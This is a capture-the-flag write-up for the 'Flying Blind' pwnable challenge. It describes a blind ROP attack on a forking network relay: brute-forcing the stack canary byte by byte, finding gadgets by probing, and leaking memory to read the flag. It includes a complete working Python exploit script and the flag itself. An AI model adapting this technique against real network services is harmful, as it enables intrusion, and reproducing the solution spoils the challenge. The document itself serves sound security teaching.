# Flying Blind — Write-up

- **Event:** Black Hat India CTF
- **Category:** Pwnable
- **Difficulty:** Hard (650 pts)
- **Target:** `l-5f234f7f7f52456e-16345.cb917a97.tb7.in:443` / `212.2.248.41:30402` (plain TCP)
- **Flag:** `BlackHatIndia{bl1nd_r0p_st0p_g4dg3t_br0p_g4dg3t_dump3d_52f5252f}`

## Challenge

The relay accepts a message, prints `Received.` and `Goodbye.`, and closes the connection. It does not echo the input, and there is no binary or libc download. The useful side channel is whether the worker reaches `Goodbye.`: a stack-protector failure or bad return address stops before that line.

The worker is forked for each connection, so its stack canary is shared between attempts. The executable is non-PIE, which makes its code and data addresses stable.

## 1. Find the overflow and recover the canary

Send data without a newline, then half-close the socket with `shutdown(SHUT_WR)`. The service reads until EOF, so the terminating newline does not overwrite the return address.

The boundary probes show the stack layout:

| Offset | Value |
| --- | --- |
| `0–71` | Input buffer and padding |
| `72–79` | Stack canary |
| `80–87` | Saved RBP |
| `88–95` | Saved RIP |

The canary is recovered one byte at a time. Start with its known null byte, append one candidate byte, and keep the candidate when the response contains `Goodbye.`. A wrong byte triggers the stack check and the worker stops before `Goodbye.`. The canary for the lab instance used here was:

```text
00 91 51 be cf 78 14 ba
```

## 2. Build a BROP leak chain

A return-address sweep found a re-entry path at `0x401490`. Returning there gives another relay prompt, which provides the BROP stop/re-entry oracle.

Differential stack probes identified a gadget at `0x4017e3` that loads the next stack word into the first argument register and returns. A simple `ret` at `0x40101a` supplies the needed stack alignment. Calling the output routine at `0x4011e0` with a chosen pointer leaks bytes from that address.

The chain is:

```text
pop-rdi-like gadget  0x4017e3
pointer to leak      <address>
ret                  0x40101a
puts-like routine    0x4011e0
re-entry             0x401490
```

At the overflow boundary, the complete payload is:

```text
'A' * 72 | canary | 'B' * 8 | chain
```

The first leak from `0x401000` returned the executable bytes beginning with the x86-64 `endbr64` sequence, confirming control of the leak argument.

## 3. Locate and read the flag

Using the leak chain, scan the mapped executable and data pages around `0x400000–0x405000`. The scan exposed useful strings such as `/flag.txt` and found the flag in the writable mapping at `0x404060`.

A direct leak of that address returned:

```text
BlackHatIndia{bl1nd_r0p_st0p_g4dg3t_br0p_g4dg3t_dump3d_52f5252f}
```

## Exploit script

This standard-library Python script recovers the canary and reads the flag from the discovered static address. Pass the current lab host and port as arguments; lab endpoints and canaries are instance-specific.

```python
#!/usr/bin/env python3
import re
import socket
import struct
import sys

HOST = sys.argv[1]
PORT = int(sys.argv[2])

BUFFER_TO_CANARY = 72
POP_RDI = 0x4017e3
RET = 0x40101a
PUTS = 0x4011e0
REENTRY = 0x401490
FLAG_ADDR = 0x404060
PROMPT = b"Flying Blind relay. Send your message:"
RECEIVED = b"\nReceived.\n"


def p64(value):
    return struct.pack("<Q", value)


def recv_until(sock, marker):
    data = b""
    while marker not in data:
        part = sock.recv(4096)
        if not part:
            break
        data += part
    return data


def exchange(payload):
    sock = socket.create_connection((HOST, PORT), timeout=3)
    sock.settimeout(1.0)
    try:
        recv_until(sock, PROMPT)
        sock.sendall(payload)
        sock.shutdown(socket.SHUT_WR)
        response = b""
        while True:
            try:
                part = sock.recv(4096)
            except socket.timeout:
                break
            if not part:
                break
            response += part
        return response
    finally:
        sock.close()


def recover_canary():
    canary = b"\x00"  # x86-64 stack canaries begin with a null byte
    for _ in range(7):
        for candidate in range(256):
            response = exchange(b"A" * BUFFER_TO_CANARY + canary + bytes([candidate]))
            if b"Goodbye." in response:
                canary += bytes([candidate])
                print(f"[+] canary prefix: {canary.hex()}")
                break
        else:
            raise RuntimeError("could not recover the next canary byte")
    return canary


def leak(address, canary):
    chain = [POP_RDI, address, RET, PUTS, REENTRY] + [REENTRY] * 8
    payload = b"A" * BUFFER_TO_CANARY + canary + b"B" * 8
    payload += b"".join(p64(word) for word in chain)
    response = exchange(payload)

    start = response.find(RECEIVED)
    end = response.rfind(PROMPT)
    if start < 0 or end < 0:
        raise RuntimeError(f"leak chain failed: {response!r}")

    data = response[start + len(RECEIVED):end]
    # puts adds one newline after the bytes it reads.
    return data[:-1] if data.endswith(b"\n") else data


def main():
    canary = recover_canary()
    data = leak(FLAG_ADDR, canary)
    match = re.search(rb"BlackHatIndia\{[^}]+\}", data)
    if not match:
        raise RuntimeError(f"no flag found at {FLAG_ADDR:#x}: {data!r}")
    print("[+] flag:", match.group().decode())


if __name__ == "__main__":
    main()
```

### Notes

- The fixed gadget and data addresses apply to this non-PIE challenge binary. If a new lab image changes the binary, repeat the address sweep and update them.
- The recovered canary and flag belong to the lab instance used for this solve. Re-run the canary oracle and memory leak against the active instance if its flag has rotated.
